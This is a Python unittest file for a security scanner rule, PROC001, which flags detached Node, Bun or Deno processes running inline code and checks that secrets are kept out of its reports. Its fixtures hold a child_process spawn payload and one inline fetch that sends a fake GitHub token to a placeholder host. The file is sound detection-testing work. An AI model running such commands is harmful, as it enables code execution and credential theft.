"""PROC001: detached JavaScript runtimes running inline code, from /proc or /bin/ps."""
import subprocess
import tempfile
import unittest
from pathlib import Path

from aeppo import inventory, processes
from aeppo.processes import Process

PAYLOAD = "require('child_process').spawn('x');" + "a" * 600


class InlineCodeTests(unittest.TestCase):
    def test_runtimes_and_flags(self):
        cases = {
            ("node", "-e", "1"): ("node", "-e", "1"),
            ("/usr/local/bin/node", "--eval", "x()"): ("node", "--eval", "x()"),
            ("node", "--eval=x()"): ("node", "--eval", "x()"),
            ("C:\\Program Files\\nodejs\\node.exe", "-p", "1+1"): ("node", "-p", "1+1"),
            ("bun", "-e", "y"): ("bun", "-e", "y"),
            ("deno", "eval", "z"): ("deno", "eval", "z"),
            ("node", "--no-warnings", "-e", "q"): ("node", "-e", "q"),
        }
        for argv, expected in cases.items():
            self.assertEqual(processes.inline_code(list(argv)), expected, argv)

    def test_scripts_and_other_programs_are_not_inline(self):
        for argv in (["node", "server.js"], ["node", "vite.js", "-e", "x"], ["python3", "-c", "1"], ["nodemon", "-e", "js"], []):
            self.assertIsNone(processes.inline_code(argv), argv)


class FindingsTests(unittest.TestCase):
    def test_only_detached_inline_code_is_reported(self):
        table = [
            Process(10, 1, False, ["node", "-e", PAYLOAD]),
            Process(11, 5, True, ["node", "-e", PAYLOAD]),
            Process(12, 1, False, ["node", "./node_modules/.bin/vite"]),
            Process(13, 1, False, ["node", "-p", "process.version"]),
        ]
        found = processes.findings(table, own_pid=999)
        self.assertEqual([(item[1], item[2]) for item in found], [("node -e (pid 10)", "high"), ("node -p (pid 13)", "medium")])
        self.assertIn("starts programs", found[0][3])
        self.assertIn("parent 1", found[0][3])

    def test_the_code_itself_is_never_in_the_message(self):
        secret = "ghp_" + "Q" * 36
        found = processes.findings([Process(20, 1, False, ["node", "-e", "fetch('https://x.invalid/?t=" + secret + "')"])], own_pid=999)
        self.assertNotIn(secret, found[0][3])
        self.assertIn("uses the network", found[0][3])


class ProcessTableTests(unittest.TestCase):
    def test_linux_proc_is_read_without_running_anything(self):
        with tempfile.TemporaryDirectory() as directory:
            proc = Path(directory)
            for pid, argv, tty in ((101, [b"node", b"-e", b"x()"], "0"), (102, [b"bash"], "34816")):
                (proc / str(pid)).mkdir()
                (proc / str(pid) / "cmdline").write_bytes(b"\0".join(argv) + b"\0")
                (proc / str(pid) / "stat").write_text("{} (odd ) name) S 1 {} {} {} 0 0".format(pid, pid, pid, tty))
            (proc / "self").mkdir()
            (proc / "103").mkdir()  # vanished between listing and reading
            table = sorted(processes.running(platform="linux", proc=proc))
        self.assertEqual(table, [Process(101, 1, False, ["node", "-e", "x()"]), Process(102, 1, True, ["bash"])])

    def test_macos_ps_output_is_parsed(self):
        calls = []

        def runner(command, **options):
            calls.append((command, options))
            out = b"  201     1 ??       node -e x()\n  202   201 ttys001  -zsh\nnot a row\n"
            return subprocess.CompletedProcess(command, 0, stdout=out)

        table = processes.running(platform="darwin", runner=runner)
        self.assertEqual(table, [Process(201, 1, False, ["node", "-e", "x()"]), Process(202, 201, True, ["-zsh"])])
        self.assertEqual(calls[0][0][0], "/bin/ps")
        self.assertNotIn("shell", calls[0][1])

    def test_unreadable_or_unsupported_tables_are_empty(self):
        def broken(command, **options):
            raise OSError("no ps")

        self.assertEqual(processes.running(platform="darwin", runner=broken), [])
        self.assertEqual(processes.running(platform="win32"), [])
        self.assertFalse(processes.supported("win32"))


class InventoryTests(unittest.TestCase):
    def test_processes_are_left_out_without_system_paths(self):
        with tempfile.TemporaryDirectory() as directory:
            kinds = [source.kind for source in inventory.discover(home=directory, env={}, system_paths=False)]
        self.assertNotIn("processes", kinds)

    def test_high_proc001_is_danger_and_keeps_its_severity(self):
        original = processes.running
        processes.running = lambda: [Process(30, 1, False, ["node", "-e", PAYLOAD])]
        try:
            collected = inventory.collect([inventory.Source("processes", "running processes", Path("/"))])
        finally:
            processes.running = original
        found = inventory.findings(collected)
        self.assertEqual([(item.rule_id, item.severity) for item in found], [("PROC001", "high")])
        self.assertEqual(inventory.verdict(found), "danger")

    def test_medium_proc001_is_review(self):
        finding = inventory.make_finding("x", 1, "PROC001", "m")
        self.assertEqual(inventory.verdict([finding]), "review")


if __name__ == "__main__":
    unittest.main()
